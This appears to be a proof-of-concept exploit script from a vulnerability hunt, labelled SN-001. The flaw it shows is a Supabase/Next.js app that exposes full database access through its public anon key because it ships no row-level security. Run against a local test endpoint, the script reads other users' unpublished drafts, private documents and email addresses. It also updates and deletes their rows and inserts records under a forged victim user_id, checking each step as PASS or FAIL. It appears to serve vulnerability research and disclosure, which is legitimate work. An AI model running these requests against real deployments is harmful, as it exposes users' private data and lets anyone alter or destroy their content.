// SN-001: Unauthenticated full CRUD with the PUBLIC anon key (NEXT_PUBLIC_SUPABASE_ANON_KEY).
// The app performs ALL DB access with this key + Clerk string filters in app code; the repo
// ships no RLS policies/migrations, so PostgREST (Supabase REST) enforces nothing.
// Attacker = anyone who views page source / JS bundle of any deployment. No account, no Clerk.
import fs from 'fs';
const env = Object.fromEntries(fs.readFileSync('/home/hatch/workspace/supanext-cve-hunt/live-repro/keys.env','utf8').trim().split('\n').map(l=>l.split(/=(.*)/s).slice(0,2)));
const B='http://127.0.0.1:3001'; const H={apikey:env.ANON, Authorization:`Bearer ${env.ANON}`,'Content-Type':'application/json',Prefer:'return=representation'};
let pass=0,fail=0; const check=(n,c)=>{console.log((c?'PASS':'FAIL')+' | '+n); c?pass++:fail++;};
const j=async(r)=>{try{return await r.json()}catch{return null}};

// self-seed fresh victim fixtures (harness is re-runnable)
const uniq=Date.now();
const VAUTH=(await (await fetch(`${B}/author?select=author_id&user_id=eq.user_victim`,{headers:H})).json())[0].author_id;
const VCAT=(await (await fetch(`${B}/category?select=cat_ref&user_id=eq.user_victim`,{headers:H})).json())[0].cat_ref;
await fetch(`${B}/documents`,{method:'POST',headers:H,body:JSON.stringify({document_id:`99999999-9999-9999-9999-${String(uniq).slice(-12)}`,document:'<p>seed doc</p>',title:'seed doc',user_id:'user_victim'})});
await fetch(`${B}/blog`,{method:'POST',headers:H,body:JSON.stringify({user_id:'user_victim',title:'seed draft '+uniq,slug:'seed-draft-'+uniq,blog_html:'<p>d</p>',published:false,shareable:false,image:'https://images.unsplash.com/photo-1.jpg',image_alt:'x',category_id:(await (await fetch(`${B}/category?select=cat_ref&user_id=eq.user_victim`,{headers:H})).json())[0].cat_ref,author_id:(await (await fetch(`${B}/author?select=author_id&user_id=eq.user_victim`,{headers:H})).json())[0].author_id,subtitle:'s',keywords:['a']})});
// 1 READ all users' unpublished drafts
let d=await j(await fetch(`${B}/blog?select=title,published,user_id`,{headers:H}));
check('READ unpublished victim draft with anon key', d?.some(x=>x.published===false));
// 2 READ private documents of another user
d=await j(await fetch(`${B}/documents?select=title,user_id`,{headers:H}));
check('READ other users documents', d?.length>=1);
// 3 READ user emails
d=await j(await fetch(`${B}/user?select=email`,{headers:H}));
check('READ user emails', d?.some(x=>String(x.email).includes('@')));
// 4 UPDATE another user's row
d=await j(await fetch(`${B}/blog?slug=eq.attacker-post`,{method:'PATCH',headers:H,body:JSON.stringify({title:'anon-was-here'})}));
check('UPDATE a blog row with anon key', d?.[0]?.title==='anon-was-here');
// 5 INSERT impersonating any user_id
d=await j(await fetch(`${B}/blog`,{method:'POST',headers:H,body:JSON.stringify({user_id:'user_victim',title:'forged-by-anon',slug:'forged-by-anon-'+Date.now(),blog_html:'<p>x</p>',published:true,shareable:true,image:'https://example.com/x.jpg',image_alt:'x',category_id:VCAT,author_id:VAUTH,subtitle:'s',keywords:['a']})}));
check('INSERT blog impersonating victim user_id', d?.[0]?.user_id==='user_victim');
// 6 DELETE another user's document
const doc=await j(await fetch(`${B}/documents?select=document_id&user_id=eq.user_victim`,{headers:H}));
if(doc?.[0]){ d=await j(await fetch(`${B}/documents?document_id=eq.${doc[0].document_id}`,{method:'DELETE',headers:H})); check('DELETE a document row with anon key', d?.length===1); }
else check('DELETE a document row with anon key', false);
console.log(`RESULT ${pass}/${pass+fail} passed`); process.exit(fail?1:0);
